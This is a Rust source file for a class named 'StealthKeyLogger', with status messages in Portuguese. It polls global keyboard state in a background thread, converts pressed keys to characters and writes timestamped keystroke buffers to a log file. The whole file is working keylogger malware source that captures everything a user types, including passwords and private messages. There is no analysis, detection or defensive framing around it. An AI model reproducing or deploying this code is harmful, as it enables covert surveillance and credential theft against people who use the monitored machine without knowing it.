use device_query::{DeviceQuery, DeviceState, Keycode};
use std::collections::HashSet;
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, Ordering};
use std::thread;
use std::time::Duration;
pub struct StealthKeyLogger {
    log_file: String,
    running: Arc<AtomicBool>,
}

impl StealthKeyLogger {
    pub fn new(log_file: &str) -> Self {
        StealthKeyLogger {
            log_file: log_file.to_string(),
            running: Arc::new(AtomicBool::new(true)),
        }
    }
    pub fn start(&self) {
        let running = self.running.clone();
        let log_file = self.log_file.clone();

        println!("Keylogger avançado iniciado em modo stealth...");
        println!("PID do processo: {}", std::process::id());

        thread::spawn(move || {
            use chrono::Local;
            use std::fs::OpenOptions;
            use std::io::{BufWriter, Write};

            let device_state = DeviceState::new();
            let mut last_keys = HashSet::new();
            let mut current_buffer = String::new();
            let mut last_log_time = std::time::Instant::now();

            let file = OpenOptions::new()
                .create(true)
                .append(true)
                .open(&log_file)
                .unwrap();

            let mut writer = BufWriter::new(file);

            fn timestamp() -> String {
                Local::now().format("[%Y-%m-%d %H:%M:%S]").to_string()
            }

            while running.load(Ordering::SeqCst) {
                let current_keys: HashSet<Keycode> = device_state.get_keys().into_iter().collect();

                let pressed_keys: Vec<&Keycode> = current_keys.difference(&last_keys).collect();

                for key in &pressed_keys {
                    if let Some(key_char) = key_to_char(key) {
                        current_buffer.push(key_char);
                    } else {
                        current_buffer.push_str(&format!("<{:?}>", key));
                    }

                    let should_flush = current_buffer.len() >= 50
                        || last_log_time.elapsed() > Duration::from_secs(2)
                        || **key == Keycode::Enter;

                    if should_flush && !current_buffer.is_empty() {
                        writeln!(writer, "{} {}", timestamp(), current_buffer).unwrap();

                        writer.flush().unwrap();

                        current_buffer.clear();
                        last_log_time = std::time::Instant::now();
                    }
                }

                last_keys = current_keys;

                thread::sleep(Duration::from_millis(100));
            }

            // flush final
            if !current_buffer.is_empty() {
                writeln!(writer, "{} {}", timestamp(), current_buffer).unwrap();

                writer.flush().unwrap();
            }
        });
    }
    pub fn stop(&self) {
        self.running.store(false, Ordering::SeqCst);
        println!("Keylogger encerrado.");
    }
}
fn key_to_char(key: &Keycode) -> Option<char> {
    match key {
        Keycode::A => Some('a'),
        Keycode::B => Some('b'),
        Keycode::C => Some('c'),
        Keycode::D => Some('d'),
        Keycode::E => Some('e'),
        Keycode::F => Some('f'),
        Keycode::G => Some('g'),
        Keycode::H => Some('h'),
        Keycode::I => Some('i'),
        Keycode::J => Some('j'),
        Keycode::K => Some('k'),
        Keycode::L => Some('l'),
        Keycode::M => Some('m'),
        Keycode::N => Some('n'),
        Keycode::O => Some('o'),
        Keycode::P => Some('p'),
        Keycode::Q => Some('q'),
        Keycode::R => Some('r'),
        Keycode::S => Some('s'),
        Keycode::T => Some('t'),
        Keycode::U => Some('u'),
        Keycode::V => Some('v'),
        Keycode::W => Some('w'),
        Keycode::X => Some('x'),
        Keycode::Y => Some('y'),
        Keycode::Z => Some('z'),
        Keycode::Space => Some(' '),
        Keycode::Enter => Some('\n'),
        _ => None,
    }
}
